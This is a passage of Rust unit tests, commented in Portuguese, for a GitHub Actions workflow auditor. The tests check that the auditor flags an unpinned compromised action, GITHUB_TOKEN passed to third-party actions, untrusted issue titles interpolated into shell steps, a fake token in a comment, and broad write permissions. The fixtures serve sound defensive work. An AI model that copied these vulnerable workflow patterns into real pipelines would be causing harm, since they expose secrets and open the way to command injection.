    fn detecta_action_comprometida_sem_sha() {
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: tj-actions/changed-files@v46\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-001"));
        assert!(has_rule(&findings, "CG-007"));
    }

    #[test]
    fn action_comprometida_coberta_pelo_lockfile_nao_e_achado() {
        // Commit travado no lockfile = código determinístico; o risco do
        // CG-007 ("sem garantia de qual código vai rodar") não se aplica.
        let lock = ActionsLock::from_yaml(
            "version: 'v0.0.3'\ndependencies:\n    'tj-actions/changed-files@v46':\n        ref: 'v46'\n        commit: 'sha1-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'\n        owner_id: 1\n        repo_id: 2\n",
        );
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: tj-actions/changed-files@v46\n";
        let findings = audit_workflow_with_lock(&wf_from(raw), &lock);
        assert!(!has_rule(&findings, "CG-001"));
        assert!(!has_rule(&findings, "CG-007"));
    }

    #[test]
    fn detecta_token_entregue_a_action_de_terceiros() {
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: some-org/some-action@v1\n        with:\n          token: ${{ secrets.GITHUB_TOKEN }}\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-011"));
    }

    #[test]
    fn detecta_token_entregue_via_env_a_action_de_terceiros() {
        // `env:` também entrega o token à action — o `with:` não é a
        // única porta. Um passo `run:` com o mesmo `env:` NÃO conta:
        // ali o token fica com o shell do próprio repositório.
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: some-org/some-action@v1\n        env:\n          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-011"));
        // O mesmo env num passo `run:` (sem `uses:`) não dispara.
        let raw2 = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: gh api user/repos\n        env:\n          GH_TOKEN: ${{ github.token }}\n";
        let findings2 = audit_workflow(&wf_from(raw2));
        assert!(!has_rule(&findings2, "CG-011"));
    }
    // ---- Auditoria 12/12, passadas 3/4 (gaps 4.3–4.5) ----

    #[test]
    fn contextos_maiusculos_nao_escapam() {
        let raw = "name: CI\non: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo \"${{ GITHUB.EVENT.ISSUE.TITLE }}\"\n      - run: echo \"${{ SECRETS.MEU_TOKEN }}\"\n";
        let findings = audit_workflow(&wf_from(raw));
        assert!(has_rule(&findings, "CG-004"), "{findings:?}");
        assert!(has_rule(&findings, "CG-005"), "{findings:?}");
    }

    #[test]
    fn segredo_em_comentario_e_ao_lado_de_referencia_e_achado() {
        let fake = format!("ghp_{}", "a".repeat(36));
        let raw = format!(
            "name: CI\non: [push]\npermissions:\n  contents: read\n# token antigo: {fake}\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo ${{{{ secrets.X }}}} {fake}\n"
        );
        let findings = audit_workflow(&wf_from(&raw));
        let cg012 = findings.iter().filter(|f| f.rule_id == "CG-012").count();
        assert_eq!(cg012, 2, "{findings:?}");
        // E o snippet continua mascarado.
        assert!(findings.iter().all(|f| !f.snippet.contains("ghp_")));
    }

    #[test]
    fn docker_sem_digest_e_achado_com_digest_nao() {
        let sem = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: docker://alpine:3.20\n";
        assert!(has_rule(&audit_workflow(&wf_from(sem)), "CG-001"));
        let com = format!(
            "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: docker://alpine@sha256:{}\n",
            "a".repeat(64)
        );
        assert!(!has_rule(&audit_workflow(&wf_from(&com)), "CG-001"));
    }

    #[test]
    fn permissoes_de_job_em_mapa_excessivas_sao_achado() {
        // 3+ escopos de escrita num job = excesso (CG-003).
        let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    permissions:\n      contents: write\n      pull-requests: write\n      issues: write\n    steps:\n      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09\n";
        assert!(has_rule(&audit_workflow(&wf_from(raw)), "CG-003"));
        // Write pontual no job é menor privilégio — não é achado.
        let ok = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    permissions:\n      contents: read\n      security-events: write\n    steps:\n      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09\n";
        assert!(!has_rule(&audit_workflow(&wf_from(ok)), "CG-003"));
    }

    #[test]
    fn snippet_tem_teto_de_tamanho() {
        let longa = "x".repeat(5000);
        let raw = format!(
            "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo \"${{{{ github.event.issue.title }}}} {longa}\"\n"
        );
        let findings = audit_workflow(&wf_from(&raw));
        assert!(findings.iter().all(|f| f.snippet.chars().count() <= 301));
    }

    #[test]
    fn actions_lock_gigante_e_ignorado_sem_travar() {
        // Gap 4.3: lockfile acima do teto = vazio (fail-closed), sem ler tudo.
        let dir = tempfile::TempDir::new().unwrap();
        let wf_dir = dir.path().join(".github").join("workflows");
        std::fs::create_dir_all(&wf_dir).unwrap();
        std::fs::write(
            wf_dir.join("actions.lock"),
            "x".repeat((MAX_WORKFLOW_BYTES + 1) as usize),
        )
        .unwrap();
        let lock = ActionsLock::load(dir.path());
        assert!(lock.pins.is_empty());
        // read_capped_string recusa diretório (não-arquivo regular).
        assert!(read_capped_string(&wf_dir, MAX_WORKFLOW_BYTES).is_err());
    }
}
